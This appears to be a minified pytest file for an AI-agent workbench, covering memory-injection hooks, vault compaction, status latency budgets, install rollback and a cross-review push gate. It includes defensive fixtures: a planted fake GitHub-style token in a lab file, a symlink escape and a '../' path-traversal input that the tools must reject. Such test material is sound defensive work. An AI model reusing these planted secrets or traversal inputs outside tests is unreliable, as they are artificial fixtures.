r_stale.stdout;agy_env=dict(env,WB_HOOK_ADAPTER="antigravity");agy_prompt_in=json.dumps({"hookEventName":"PreInvocation","conversationId":"agy-conv-1","cwd":str(wt_a),"lastUserInput":"tune shader pipeline ash luma in engine",});r_agy_p=_run_t([hook_py],agy_env,input=agy_prompt_in);assert r_agy_p.returncode==0 and r_agy_p.stdout.strip();agy_p_doc=json.loads(r_agy_p.stdout);agy_msg=agy_p_doc["injectSteps"][0]["systemMessage"]["systemMessage"];assert "SKYFOUNDRY_SECRET_RULE_ALPHA" in agy_msg;assert "GLOBAL_RULE_GAMMA" in agy_msg;assert "FACTORIO_SECRET_RULE_BETA" not in agy_msg;agy_tool_in=json.dumps({"hookEventName":"PreToolUse","conversationId":"agy-conv-2","cwd":str(wt_a),"toolCall":{"name":"run_command","args":{"CommandLine":"cargo run --release -- --smoke"}},});r_agy_t=_run_t([hook_py],agy_env,input=agy_tool_in);assert r_agy_t.returncode==0 and r_agy_t.stdout.strip();agy_t_doc=json.loads(r_agy_t.stdout);assert agy_t_doc["decision"]=="allow";assert "SKYFOUNDRY_SECRET_RULE_ALPHA" in agy_t_doc["reason"];assert "FACTORIO_SECRET_RULE_BETA" not in agy_t_doc["reason"];cdx_env=dict(env,WB_HOOK_ADAPTER="codex");cdx_prompt_in=json.dumps({"hook_event_name":"UserPromptSubmit","session_id":"cdx-sess-1","cwd":str(repo_b),"prompt":"tune shader pipeline ash luma in sprites",});r_cdx_p=_run_t([hook_py],cdx_env,input=cdx_prompt_in);assert r_cdx_p.returncode==0 and r_cdx_p.stdout.strip();cdx_p_doc=json.loads(r_cdx_p.stdout);cdx_msg=cdx_p_doc["hookSpecificOutput"]["additionalContext"];assert cdx_p_doc["hookSpecificOutput"]["hookEventName"]=="UserPromptSubmit"
 assert "FACTORIO_SECRET_RULE_BETA" in cdx_msg;assert "GLOBAL_RULE_GAMMA" in cdx_msg;assert "SKYFOUNDRY_SECRET_RULE_ALPHA" not in cdx_msg;cdx_tool_in=json.dumps({"hook_event_name":"PreToolUse","session_id":"cdx-sess-2","cwd":str(repo_b),"tool_name":"Bash","tool_input":{"command":"factorio-run blender -b -P render.py"},});r_cdx_t=_run_t([hook_py],cdx_env,input=cdx_tool_in);assert r_cdx_t.returncode==0 and r_cdx_t.stdout.strip();cdx_t_doc=json.loads(r_cdx_t.stdout);assert cdx_t_doc["hookSpecificOutput"]["hookEventName"]=="PreToolUse";assert "FACTORIO_SECRET_RULE_BETA" in cdx_t_doc["hookSpecificOutput"]["additionalContext"];assert "SKYFOUNDRY_SECRET_RULE_ALPHA" not in cdx_t_doc["hookSpecificOutput"]["additionalContext"];unrec_in=json.dumps({"hook_event_name":"UserPromptSubmit","session_id":"cdx-unrec","cwd":str(unrecognized_dir),"prompt":"tune shader pipeline ash luma",});r_unrec=_run_t([hook_py],cdx_env,input=unrec_in);assert r_unrec.returncode==0 and r_unrec.stdout=="";sandbox_in=json.dumps({"hook_event_name":"UserPromptSubmit","session_id":"cdx-sbx","cwd":str(repo_a),"prompt":"tune shader pipeline ash luma",});r_sbx=_run_t([hook_py],dict(cdx_env,WB_REVIEW_SANDBOX="1"),input=sandbox_in);assert r_sbx.returncode==0 and r_sbx.stdout==""
 def _claude_slug(p:Path)->str:import re as _re;return _re.sub(r"[^A-Za-z0-9]","-",str(p.resolve()))
 claude_projects=tp/".claude/projects";leg_a=claude_projects/_claude_slug(repo_a)/"memory";leg_b=claude_projects/_claude_slug(repo_b)/"memory";leg_private=claude_projects/_claude_slug(tp/"private-taxes")/"memory"
 for ld in(leg_a,leg_b,leg_private):ld.mkdir(parents=True)
 (leg_a.parent/"s.jsonl").write_text(json.dumps({"cwd":str(repo_a.resolve())})+"\n");(leg_b.parent/"s.jsonl").write_text(json.dumps({"cwd":str(repo_b.resolve())})+"\n");(leg_private.parent/"s.jsonl").write_text(json.dumps({"cwd":str((tp/"private-taxes").resolve())})+"\n");(leg_a/"feedback_collision.md").write_text("---\nname: Legacy A note\ndescription: A legacy\ntype: feedback\n---\nLEGACY_FROM_SKYFOUNDRY\n",);(leg_b/"feedback_collision.md").write_text("---\nname: Legacy B note\ndescription: B legacy\ntype: feedback\n---\nLEGACY_FROM_FACTORIO_MOD\n",);(leg_private/"secret_tax.md").write_text("---\nname: Private taxes\ntype: user\n---\nNEVER_IMPORT_OUTSIDE_CODE_DIR\n",);before_files=sorted(p.name for p in canonical_mem.glob("*.md"));r_prev=_run_t([wbmem_bin,"import","--preview"],env);assert r_prev.returncode==0;assert "feedback_collision" in r_prev.stdout;assert "secret_tax" not in r_prev.stdout;assert sorted(p.name for p in canonical_mem.glob("*.md"))==before_files;r_app=_run_t([wbmem_bin,"import","--apply"],env);assert r_app.returncode==0;assert(leg_a/"feedback_collision.md").is_file();assert(leg_b/"feedback_collision.md").is_file();all_imported_text="\n".join(p.read_text()for p in canonical_mem.glob("*.md"));assert "LEGACY_FROM_SKYFOUNDRY" in all_imported_text;assert "LEGACY_FROM_FACTORIO_MOD" in all_imported_text;assert "NEVER_IMPORT_OUTSIDE_CODE_DIR" not in all_imported_text;sys.path.insert(0,str(REPO/"lib"));import importlib;import wbconf as repo_wbconf;import wbmemory as repo_wbmemory;importlib.reload(repo_wbconf);importlib.reload(repo_wbmemory);mem_hook_mod=_load_script("mem_inject_bench",REPO/"hooks"/"memory-inject.py");bench_state=tp/"bench-mem-state";bench_state.mkdir();bench_cfg=dict(repo_wbconf.DEFAULTS,name="User");old_mem_env=os.environ.get("FACTORIO_WB_MEMORY_DIR");os.environ["FACTORIO_WB_MEMORY_DIR"]=str(canonical_mem)
 try:
  now_dt=datetime.datetime(2026,12,26,20,0,0);t_cold0=time.perf_counter();cold_res=mem_hook_mod.decide({"event":"prompt","session_id":"cold-0","cwd":str(repo_a),"prompt":"tune shader pipeline ash luma"},bench_cfg,str(bench_state),now_dt,);cold_ms=(time.perf_counter()-t_cold0)*1000.0;assert cold_res is not None and "SKYFOUNDRY_SECRET_RULE_ALPHA" in cold_res["context"];warm_samples=[]
  for idx in range(15):t0=time.perf_counter();wres=mem_hook_mod.decide({"event":"prompt","session_id":f"warm-{idx}","cwd":str(wt_a),"prompt":"tune shader pipeline ash luma"},bench_cfg,str(bench_state),now_dt,);warm_samples.append((time.perf_counter()-t0)*1000.0);assert wres is not None
  warm_p50=statistics.median(warm_samples);assert warm_p50<=10.0
 finally:
  if old_mem_env is None:os.environ.pop("FACTORIO_WB_MEMORY_DIR",None)
  else:os.environ["FACTORIO_WB_MEMORY_DIR"]=old_mem_env
def test_w6_vault_compact_fences_ambiguity_crash_safety_and_bloat_warnings(tmp_path:Path):
 tp=tmp_path;env=_env(tp);_inst_ok(env);vc_bin=_lbin(tp,"vault-compact");vr_bin=_lbin(tp,"vault-recall");wbs_bin=_lbin(tp,"wb-status");assert Path(vc_bin).is_file();projects_dir=tp/"vault/Projects";projects_dir.mkdir(parents=True,exist_ok=True);newest_b1=NL.join(["- **2026-12-26 | START HERE - ROUND 33 ASH BREAK SLICE:**","  - Verify one-bay parity gate.","  ```markdown","  ## Fake Heading Inside Backtick Fence","  - **2020-01-01 | Fake older bullet inside fence**","  ```",]);newest_b2=NL.join(["- **2026-12-26 | PLAYTEST #6 CHECKPOINTS:**","  - Exported cp1..cp5 checkpoints.","  ~~~md","  ## Next session (start here)","  ### 2019-05-05 Fake subheading inside tilde fence","  ~~~",]);older_blocks=[]
 for day in("2026-12-25","2026-12-24","2026-12-23","2026-12-22","2026-12-21","2026-12-20"):pad_lines=[f"  - Round detail line {i} for {day}: "+("x"*180)for i in range(95)];older_blocks.append(f"- **{day} | Archived Round Summary ({day}):**"+NL+NL.join(pad_lines))
 custom_tail=NL.join(["## Concept Summary","","3-story vertical contraption factory over volcanic cloud sea.","","## Unrecognized Custom Studio Notes","","```rust","## Not a markdown heading inside rust fence","fn keep_exact() {}","```","- Every single byte of this custom section must survive compaction untouched.","",]);full_118k=NL.join(["# Skygame","","**Status (2026-12-26):** Round 32 certified green.","","## Next session (start here)","",newest_b1,"",newest_b2,"",(NL+NL).join(older_blocks),"",custom_tail,]);topic_file=projects_dir/"Skygame.md";hist_file=projects_dir/"Skygame - History.md";topic_file.write_text(full_118k);assert topic_file.stat().st_size>110_000;r_st_warn=_run_t([wbs_bin],env);assert r_st_warn.returncode==0 and "vault-compact" in r_st_warn.stdout and "Skygame" in r_st_warn.stdout;r_vr_warn=_run_t([vr_bin,"Skygame","--today","2026-12-26"],env);assert r_vr_warn.returncode==0 and "vault-compact" in r_vr_warn.stdout;r_dry=_run_t([vc_bin,"Skygame","--dry-run"],env);assert r_dry.returncode==0;assert topic_file.read_text()==full_118k;assert not hist_file.exists();r_cmp=_run_t([vc_bin,"Skygame"],env);assert r_cmp.returncode==0;assert(projects_dir/".vault-compact.lock").is_file();compacted_text=topic_file.read_text();assert len(compacted_text.encode("utf-8"))<15_000;assert newest_b1 in compacted_text;assert newest_b2 in compacted_text;assert custom_tail.strip()in compacted_text
 for day in("2026-12-25","2026-12-20"):assert f"Archived Round Summary ({day})" not in compacted_text;assert f"Archived Round Summary ({day})" in hist_file.read_text()
 hist_snap=hist_file.read_text();r_idem=_run_t([vc_bin,"Skygame"],env);assert r_idem.returncode==0;assert topic_file.read_text()==compacted_text;assert hist_file.read_text()==hist_snap;sub_topic=projects_dir/"SubheadProj.md";sub_topic.write_text(NL.join(["# SubheadProj","","## Next session (start here)","","### 2026-12-26 Latest milestone","- Active item.","","### 2026-12-20 Older milestone","- Archived subheading item.","","## Architecture","Preserved tail.","",]),);r_sub=_run_t([vc_bin,"SubheadProj"],env);assert r_sub.returncode==0;assert "2026-12-26 Latest milestone" in sub_topic.read_text();assert "2026-12-20 Older milestone" not in sub_topic.read_text();assert "2026-12-20 Older milestone" in(projects_dir/"SubheadProj - History.md").read_text();ambig_cases=[NL.join(["# Dup","## Next session (start here)","- **2026-12-26 | A**","## Concept","Text","## Next session (start here) (2026-12-22)","- **2026-12-22 | B**","",]),NL.join(["# BadOrder","## Next session (start here)","- **2026-12-20 | Older first**","- **2026-12-26 | Newer second**","",]),NL.join(["# UndatedMix","## Next session (start here)","- **2026-12-26 | Dated**","- **Round 27 Visual Proof Suite (no leading ISO date)**","",]),NL.join(["# UnclosedFence","## Next session (start here)","- **2026-12-26 | Latest**","  ```python","  x = 1","- **2026-12-20 | Older**","",]),]
 for idx,bad_md in enumerate(ambig_cases):af=projects_dir/f"Ambig{idx}.md";af.write_text(bad_md);ra=_run_t([vc_bin,f"Ambig{idx}"],env);assert ra.returncode!=0;assert af.read_text()==bad_md;assert not(projects_dir/f"Ambig{idx} - History.md").exists()
 sys.path.insert(0,str(REPO/"lib"));import importlib;import wbvault;importlib.reload(wbvault);crash_topic=projects_dir/"CrashTest.md";crash_hist=projects_dir/"CrashTest - History.md";crash_orig=NL.join(["# CrashTest","## Next session (start here)","- **2026-12-26 | Keep me**","- **2026-12-21 | Archive me once**","## Notes","Keep notes.","",]);crash_topic.write_text(crash_orig)
 def _concurrent_mutator():crash_topic.write_text(crash_orig+"\nConcurrent user line!\n")
 rc_conc,msg_conc=wbvault.compact_project(str(tp/"vault"),"CrashTest",dry_run=False,_before_write_hook=_concurrent_mutator,);assert rc_conc!=0 and "changed" in msg_conc.lower();assert "Concurrent user line!" in crash_topic.read_text();assert not crash_hist.exists();crash_topic.write_text(crash_orig)
 def _boom_after_history():raise RuntimeError("simulated power loss after History.md replace")
 try:wbvault.compact_project(str(tp/"vault"),"CrashTest",dry_run=False,_after_history_write_hook=_boom_after_history,);raise AssertionError("expected RuntimeError from crash hook")
 except RuntimeError:pass
 assert crash_hist.is_file()and "Archive me once" in crash_hist.read_text();assert crash_topic.read_text()==crash_orig;rc_rec,_=wbvault.compact_project(str(tp/"vault"),"CrashTest",dry_run=False);assert rc_rec==0;assert crash_hist.read_text().count("Archive me once")==1;assert "Archive me once" not in crash_topic.read_text();assert "Keep me" in crash_topic.read_text()
def test_w7_fast_bounded_wb_status_tree_cache_and_deep_mode(tmp_path:Path):
 tp=tmp_path;import hashlib;import statistics;import time;env=_env(tp);fake_tmp=tp/"host-tmp";fake_tmp.mkdir();env["WB_TMP_DIR"]=str(fake_tmp);_inst_ok(env);wbs_bin=_lbin(tp,"wb-status");wt_bin=_lbin(tp,"wt")
 def _mk_repo_with_origin(name:str)->tuple[Path,Path]:bare=tp/"remotes"/f"{name}.git";repo=tp/"code"/name;bare.parent.mkdir(parents=True,exist_ok=True);repo.mkdir(parents=True,exist_ok=True);_run_ok(["git","init","-q","--bare","-b","main",str(bare)],env);_g("git",str(repo),env,"init","-q","-b","main");_g("git",str(repo),env,"config","user.email","t@e.c");_g("git",str(repo),env,"config","user.name","T");_g("git",str(repo),env,"remote","add","origin",str(bare));(repo/"src.rs").write_text("pub fn ok() {}\n");_g("git",str(repo),env,"add",".");_g("git",str(repo),env,"commit","-q","-m","init");_g("git",str(repo),dict(env,REVIEW_SKIP="seed"),"push","-q","-u","origin","main");_g("git",str(repo),env,"fetch","-q","origin");return repo,bare
 repos={}
 for nm in("repo-ahead","repo-gap","repo-clean-1","repo-clean-2","repo-clean-3","repo-clean-4"):repos[nm],_=_mk_repo_with_origin(nm)
 ra=repos["repo-ahead"];(ra/"src.rs").write_text("pub fn ok() { /* unpushed */ }\n");_g("git",str(ra),env,"add","src.rs");_g("git",str(ra),env,"commit","-q","-m","local ahead commit");rg=repos["repo-gap"];(rg/".gitignore").write_text("*.glb\n");glb_data=b"glTF_VALID_PAYLOAD_V1";glb_sha=hashlib.sha256(glb_data).hexdigest();(rg/"ramp.glb").write_bytes(glb_data);(rg/"SHA256SUMS.pinned").write_text(f"{glb_sha}  ramp.glb\n");_g("git",str(rg),env,"add",".gitignore","SHA256SUMS.pinned");_g("git",str(rg),env,"commit","-q","-m","manifest gap");rc1=repos["repo-clean-1"];(rc1/"mesh.bin").write_bytes(glb_data);(rc1/"SHA256SUMS.pinned").write_text(f"{glb_sha}  mesh.bin\n");_g("git",str(rc1),env,"add","mesh.bin","SHA256SUMS.pinned");_g("git",str(rc1),env,"commit","-q","-m","valid manifest");_g("git",str(rc1),dict(env,REVIEW_SKIP="seed"),"push","-q","origin","main");wt_unmerged=Path(_run_ok([wt_bin,"create",str(rc1),"wt-unmerged"],env,capture_output=True,text=True).stdout.strip());(wt_unmerged/"src.rs").write_text("pub fn feat() {}\n");_g("git",str(wt_unmerged),env,"add","src.rs");_g("git",str(wt_unmerged),env,"commit","-q","-m","unmerged feat");wt_dirty=Path(_run_ok([wt_bin,"create",str(rc1),"wt-dirty"],env,capture_output=True,text=True).stdout.strip());(wt_dirty/"src.rs").write_text("pub fn dirty_tracked() {}\n");wt_detached=Path(_run_ok([wt_bin,"create",str(rc1),"wt-detached"],env,capture_output=True,text=True).stdout.strip());_g("git",str(wt_detached),env,"checkout","-q","--detach","HEAD");_wt_shared=Path(_run_ok([wt_bin,"create",str(rc1),"wt-shared"],env,capture_output=True,text=True).stdout.strip());t_cold0=time.perf_counter();r_cold=_run_t([wbs_bin],env);cold_ms=(time.perf_counter()-t_cold0)*1000.0;assert r_cold.returncode==0 and cold_ms<=1500.0;out_cold=r_cold.stdout;cold_lines=out_cold.splitlines();ln_ahead=next((ln for ln in cold_lines if "repo-ahead" in ln),"");ln_gap=next((ln for ln in cold_lines if "repo-gap" in ln),"");ln_wt_unm=next((ln for ln in cold_lines if "wt-unmerged" in ln),"");ln_wt_drt=next((ln for ln in cold_lines if "wt-dirty" in ln),"");ln_wt_det=next((ln for ln in cold_lines if "wt-detached" in ln),"");assert "+1 ahead of origin/main" in ln_ahead and "fetched" in ln_ahead and "needs cross-review" in ln_ahead;assert "MANIFEST GAP:" in ln_gap;assert "[unmerged]" in ln_wt_unm and "[+1, needs cross-review]" in ln_wt_unm;assert "[1 dirty" in ln_wt_drt;assert "[detached]" in ln_wt_det;real_git=REAL_GIT;git_wrap_dir=tp/"git-wrap";git_wrap_dir.mkdir();ls_tree_log=tp/"ls-tree-calls.log";_stub(git_wrap_dir/"git",NL.join(["#!/bin/sh","case \"$*\" in",f"  *ls-tree*) echo \"$*\" >> {str(ls_tree_log)!r} ;;","esac",f"exec {real_git!r} \"$@\"","",]),)
 wrap_env=dict(env,PATH=f"{git_wrap_dir}:{env['PATH']}");r_warm_check=_run_t([wbs_bin],wrap_env);assert r_warm_check.returncode==0;assert not ls_tree_log.exists();assert "[deferred" not in r_warm_check.stdout
 for req_tok in("repo-ahead","repo-gap","wt-unmerged","wt-dirty","wt-detached"):assert req_tok in r_warm_check.stdout
 wall_ms_samples=[]
 for _ in range(5):t0=time.perf_counter();rb=_run_t([wbs_bin],env);wall_ms_samples.append((time.perf_counter()-t0)*1000.0);assert rb.returncode==0 and "[deferred" not in rb.stdout and "repo-gap" in rb.stdout
 p50_ms=statistics.median(wall_ms_samples);w7_budget=600.0 if os.environ.get("WB_CI_RELAXED_PERF")=="1" else 150.0;assert p50_ms<=w7_budget;r_def=_run_t([wbs_bin],dict(env,WB_STATUS_BUDGET_MS="0"));assert r_def.returncode==0 and "[deferred: use --deep]" in r_def.stdout;(rc1/"mesh.bin").write_bytes(b"CORRUPTED_ON_DISK_BYTES");unarchived_lab=fake_tmp/"skyfoundry-ash-lab-v3";unarchived_lab.mkdir()
 with open(unarchived_lab/"bake.png","wb")as f:f.write(b"\x89PNG\r\n\x1a\n"+(b"\x00"*(11*1024*1024)))
 sym_lab=fake_tmp/"symlink-evil-lab";sym_lab.symlink_to(unarchived_lab);r_no_deep=_run_t([wbs_bin],env);assert "skyfoundry-ash-lab-v3" not in r_no_deep.stdout;r_deep=_run_t([wbs_bin,"--deep"],env);assert r_deep.returncode==0;assert "mesh.bin" in r_deep.stdout and "sha-256" in r_deep.stdout.lower();assert "skyfoundry-ash-lab-v3" in r_deep.stdout;assert "symlink-evil-lab" not in r_deep.stdout
def test_hook_fastpath_latency_budgets_and_full_inventory_install_rollback(tmp_path):
 tp=tmp_path;import statistics;import time;sh_exe='/bin/dash' if os.path.isfile('/bin/dash')else '/bin/sh';payloads=[json.dumps({'tool_name':'Bash','tool_input':{'command':'git status --short && ls -la src'}}),json.dumps({'tool_name':'Bash','tool_input':{'command':'pytest -q tests/test_sim.py'}}),json.dumps({'tool_name':'Bash','tool_input':{'command':"rg -n 'AdapterInfo' crates/ && git diff --stat"}}),json.dumps({'hookEventName':'PreToolUse','toolCall':{'name':'run_command','args':{'CommandLine':'python3 -m unittest && echo ok'}}})]
 for hook_name in('wait-guard.sh','review-gate.sh','helper-hint.sh'):
  hook_path=str(REPO/'hooks'/hook_name);subprocess.run([sh_exe,hook_path],input=payloads[0],capture_output=True,text=True,check=True);samples_ms=[]
  for i in range(25):pl=payloads[i%len(payloads)];t0=time.perf_counter();r=subprocess.run([sh_exe,hook_path],input=pl,capture_output=True,text=True);samples_ms.append((time.perf_counter()-t0)*1000.0);assert r.returncode==0 and r.stdout==''
  s_sorted=sorted(samples_ms);p50=statistics.median(s_sorted);p95=s_sorted[min(len(s_sorted)-1,int(0.95*len(s_sorted)))];p50_cap=15.0 if os.environ.get('WB_CI_RELAXED_PERF')=='1' else 2.5;p95_cap=30.0 if os.environ.get('WB_CI_RELAXED_PERF')=='1' else 5.0;assert p50<=p50_cap;assert p95<=p95_cap
 env=_env(tp);iso_codex=tp/'.codex';env['CODEX_HOME']=str(iso_codex);(tp/'.local/bin').mkdir(parents=True);old_cr=tp/'.local/bin'/'cross-review';old_cr.write_text("#!/bin/sh\necho 'OLD_V0_CROSS_REVIEW'\n");old_cr.chmod(493);absent_before=tp/'.local/bin'/'wb-run';assert not absent_before.exists();ext_skill_target=tp/'external-skill-src';ext_skill_target.mkdir();(ext_skill_target/'SKILL.md').write_text('# Custom user symlinked cross-review skill\n');(tp/'.agents/skills').mkdir(parents=True);skill_link=tp/'.agents/skills'/'cross-review';skill_link.symlink_to(ext_skill_target);(tp/'.gemini/config').mkdir(parents=True);(tp/'.gemini'/'GEMINI.md').write_text('# Pre-existing Gemini notes\n');(tp/'.gemini/config'/'hooks.json').write_text('{"user-hook":{"Stop":[{"command":"echo keep"}]}}\n');iso_codex.mkdir(parents=True);(iso_codex/'AGENTS.md').write_text('# Pre-existing Codex notes\n')
 def _assert_pre_install_state_intact():
  assert old_cr.read_text()=="#!/bin/sh\necho 'OLD_V0_CROSS_REVIEW'\n";assert not absent_before.exists();assert skill_link.is_symlink()and os.readlink(skill_link)==str(ext_skill_target);assert(tp/'.gemini'/'GEMINI.md').read_text()=='# Pre-existing Gemini notes\n';assert json.loads((tp/'.gemini/config'/'hooks.json').read_text())=={'user-hook':{'Stop':[{'command':'echo keep'}]}};assert(iso_codex/'AGENTS.md').read_text()=='# Pre-existing Codex notes\n';assert not(iso_codex/'hooks.json').exists()
 r_mid=_run_t([str(REPO/'install.sh'),'--check-after'],dict(env,WB_SIMULATE_INSTALL_FAIL='mid'));assert r_mid.returncode!=0 and 'rolling back' in r_mid.stderr.lower();_assert_pre_install_state_intact();r_chk_fail=_run_t([str(REPO/'install.sh'),'--check-after'],dict(env,WB_SIMULATE_CHECK_FAIL='1'));assert r_chk_fail.returncode!=0 and 'rolling back' in r_chk_fail.stderr.lower();_assert_pre_install_state_intact();r_good=_run_t([str(REPO/'install.sh'),'--check-after'],env);assert r_good.returncode==0;assert absent_before.is_file()
def test_r01_reg(tmp_path:Path):
 tp=tmp_path;import hashlib;import shutil;env=_ec(tp);mem_dir=tp/".local/share/factorio-workbench/memory";mem_dir.mkdir(parents=True);_d=mem_dir/"keep_user_note.md";_d.write_text("---\nname: Keep me\n---\nDO_NOT_DELETE\n");ac=_run_t([str(REPO/"install.sh"),"--check-after"],dict(env,WB_SIMULATE_INSTALL_FAIL="mid"));assert ac.returncode!=0;assert _d.is_file()and "DO_NOT_DELETE" in _d.read_text();assert not(tp/"vault"/"Open Threads.md").exists();_inst_ok(env);cr=_lbin(tp,"cross-review");_c=_lbin(tp,"wb-git-pre-push");_j=_lbin(tp,"wb-verify");_z=_lbin(tp,"wb-run");_n=_lbin(tp,"wb-rm-worktree");ad=_lbin(tp,"wt");_r=_lbin(tp,"wb-archive-lab");_o=_lbin(tp,"wb-memory");ae=_lbin(tp,"vault-compact");af=_lbin(tp,"vault-recall");hh=str(tp/".local/share/factorio-workbench/hooks"/"helper-hint.sh");_l=tp/".local/share/factorio-workbench"/"git-hooks";assert not(_l/"push-to-checkout").exists();assert not(_l/"proc-receive").exists();_stub(tp/".local/bin"/"codex",NL.join(["#!/usr/bin/env python3","import os, sys","sys.stdin.read()","m = os.environ.get('R1_CDX_MODE', 'ok')","if m == 'heading_blocker':","    print('Verdict: ISSUES\\n### Blocker: broken invariant at lib.rs:10')","elif m == 'bare_blocker':","    print('Verdict: ISSUES\\nBlocker\\n- unguarded unwrap at lib.rs:20')","else:","    print('Verdict: OK\\nClean.')","",]),);_stub(tp/".local/bin"/"agy",AGY_STUB);ak=tp/"r1-origin.git";_a=tp/"code"/"r1repo";_a.mkdir(parents=True);_run_ok(["git","init","-q","--bare","-b","main",str(ak)],env);_g("git",str(_a),env,"init","-q","-b","main");_g("git",str(_a),env,"config","user.email","t@e.c");_g("git",str(_a),env,"config","user.name","T");_g("git",str(_a),env,"remote","add","origin",str(ak));(_a/"a.rs").write_text("fn a() -> u32 { 1 }\n");_g("git",str(_a),env,"add",".");_g("git",str(_a),env,"commit","-q","-m","c1");_g("git",str(_a),dict(env,REVIEW_SKIP="seed"),"push","-q","-u","origin","main");(_a/"a.rs").write_text("fn a() -> u32 { 2 }\n");_g("git",str(_a),env,"commit","-am","c2","-q");(_a/"a.rs").write_text("fn a() -> u32 { 3 }\n");_g("git",str(_a),env,"commit","-am","c3","-q");_s=tp/"notes.md";_s.write_text("notes\n");ao=_run_t([cr,"--kind","code","--goal","g","--repo",str(_a),"--diff","origin/main...HEAD","--round","3","--notes",str(_s)],env);assert ao.returncode==2;_run_ok([cr,"--kind","code","--goal","empty","--repo",str(_a),"--diff","HEAD..HEAD"],env,capture_output=True);al=_run_t(["git","-C",str(_a),"push","origin","main"],env)
 assert al.returncode!=0;_run_ok([cr,"--kind","code","--goal","partial","--repo",str(_a),"--diff","HEAD~1..HEAD"],env,capture_output=True);_k=_run_t(["git","-C",str(_a),"push","origin","main"],env);assert _k.returncode!=0 and "does not cover remote tip" in(_k.stderr+_k.stdout)
 for _t in("heading_blocker","bare_blocker"):_run_ok([cr,"--reviewer","codex","--kind","code","--goal","r2","--repo",str(_a),"--diff","origin/main...HEAD","--round","2","--notes",str(_s)],dict(env,R1_CDX_MODE=_t),capture_output=True);am=_run_t(["git","-C",str(_a),"push","origin","main"],env);assert am.returncode!=0
 _run_ok([cr,"--kind","code","--goal","full","--repo",str(_a),"--diff","origin/main...HEAD"],env,capture_output=True);ag=_run_t(["git","-C",str(_a),"push","origin","main"],env);assert ag.returncode==0;_b=tp/"custom-hooks";_b.mkdir();_g("git",str(_a),env,"config","core.hooksPath",str(_b));_stub(_b/"pre-push","#!/bin/sh\necho hook1\n");_run_ok([_c,"install","--repo",str(_a)],env,capture_output=True);assert(_b/"pre-push.wb-chained").is_file();_stub(_b/"pre-push","#!/bin/sh\necho hook2\n");_run_ok([_c,"install","--repo",str(_a)],env,capture_output=True);assert "hook1" in(_b/"pre-push.wb-chained").read_text();assert "hook2" in(_b/"pre-push.wb-chained.2").read_text();_y=_run_t([_c,"uninstall","--repo",str(_a),"--dry-run"],env);assert _y.returncode==0 and "managed-pre-push" in(_b/"pre-push").read_text();aa=_a/"nested"/"sub";aa.mkdir(parents=True);payload=b"BLOB_OK";(_a/"asset.bin").write_bytes(payload);(_a/"SHA256SUMS").write_text(f"{hashlib.sha256(payload).hexdigest()}  asset.bin\n");_g("git",str(_a),env,"add","asset.bin","SHA256SUMS");_g("git",str(_a),env,"commit","-q","-m","add root manifest");_u=_run_t([_j,"--repo",str(aa)],env);assert _u.returncode==0 and "1 manifest" in _u.stdout;_h=Path(_run_ok([ad,"create",str(_a),"sym-dist"],env,capture_output=True,text=True).stdout.strip());(_h/"dist").mkdir();(_h/"dist"/"only_copy.tar.gz").write_bytes(b"UNIQUE_TAR");(_a/"dist").symlink_to(_h/"dist");_v=_run_t([_n,"sym-dist"],env);assert _v.returncode!=0 and _h.is_dir();(_a/"dist").unlink();_w=tp/"sec-lab";_w.mkdir();(_w/"disguised.bin").write_text("token = ghp_"+"Q"*30+"\n");_p=_run_t([_r,str(_w),str(tp/"vault/Plans"/"sec-out")],env)
 assert _p.returncode==3 and not(tp/"vault/Plans"/"sec-out").exists();_e=tp/"neg-bevy";_stub(_e,NL.join(["#!/usr/bin/env python3","import os, sys","m = os.environ['NEG_ADAPTER']","if m == 'swiftshader':","    print('INFO bevy_render::renderer: AdapterInfo { name: \"SwiftShader Device\", device_type: Cpu, driver: \"SwiftShader\", backend: Vulkan }')","elif m == 'gl_llvmpipe':","    print('INFO bevy_render::renderer: AdapterInfo { name: \"llvmpipe (LLVM 19)\", device_type: Cpu, driver: \"llvmpipe\", backend: Gl }')","elif m == 'unlabelled':","    print('AdapterInfo { name: \"llvmpipe (LLVM 19)\", device_type: Cpu, driver: \"llvmpipe\", backend: Vulkan }')","elif m == 'affinity':","    print('SMOKE_READY LP=' + os.environ.get('LP_NUM_THREADS', ''))","    print('INFO bevy_render::renderer: AdapterInfo { name: \"llvmpipe (LLVM 19)\", device_type: Cpu, driver: \"llvmpipe\", backend: Vulkan }')","",]),)
 for an in("swiftshader","gl_llvmpipe","unlabelled"):rn=_run_t([_z,"bevy-lavapipe","--",str(_e)],dict(env,NEG_ADAPTER=an));assert rn.returncode==2
 if shutil.which("taskset"):_q=str(min(os.sched_getaffinity(0)))if hasattr(os,"sched_getaffinity")else "0";ra=_run_t(["taskset","-c",_q,_z,"bevy-lavapipe","--",str(_e)],dict(env,NEG_ADAPTER="affinity"));assert ra.returncode==0 and "SMOKE_READY LP=1" in ra.stdout
 ah=_run_t([hh],env,input=json.dumps({"session_id":"r1-wt","tool_name":"Bash","tool_input":{"command":"wt rm old-branch"}}));assert "wb-rm-worktree" in json.loads(ah.stdout)["hookSpecificOutput"]["additionalContext"];_f=tp/"vault"/"Outside.md";_f.write_text("# Outside\n## Next session (start here)\n- **2026-12-26 | A**\n- **2026-12-20 | B**\n");ai=_run_t([ae,"../Outside"],env);assert ai.returncode!=0 and "2026-12-20" in _f.read_text();_i=tp/"vault/Projects"/"FenceRecall.md";_i.write_text("# FenceRecall\n```md\n## Next session (start here) (2099-01-01)\nFAKE\n```\n## Next session (start here) (2026-12-26)\n- REAL_ITEM\n",);aj=_run_t([af,"FenceRecall","--today","2026-12-26"],env);assert aj.returncode==0 and "2026-12-26" in aj.stdout and "2099-01-01" not in aj.stdout
 for amb in("foo-bar","foo_bar"):ap=tp/"code"/amb;ap.mkdir(parents=True);_g("git",str(ap),env,"init","-q","-b","main")
 import re as _re;_x=_re.sub(r"[^A-Za-z0-9]","-",str((tp/"code"/"foo-bar").resolve()));_m=tp/".claude/projects"/_x/"memory";_m.mkdir(parents=True);(_m/"ambig.md").write_text("---\nname: Ambig\n---\nAMBIG_SECRET\n");ab=_run_t([_o,"import","--apply"],env);assert ab.returncode==0 and "ambiguous" in ab.stderr.lower();assert not any("AMBIG_SECRET" in p.read_text()for p in mem_dir.glob("*.md"))
def test_r02_reg(tmp_path:Path):
 tp=tmp_path;import importlib;import time;al=_load_script("repo_install_r2",REPO/"install.py")
 for bf in("Bash(wb-run *)","Bash(wb-rm-worktree *)","Bash(wb-archive-lab *)"):assert bf not in al.CLAUDE_ALLOW
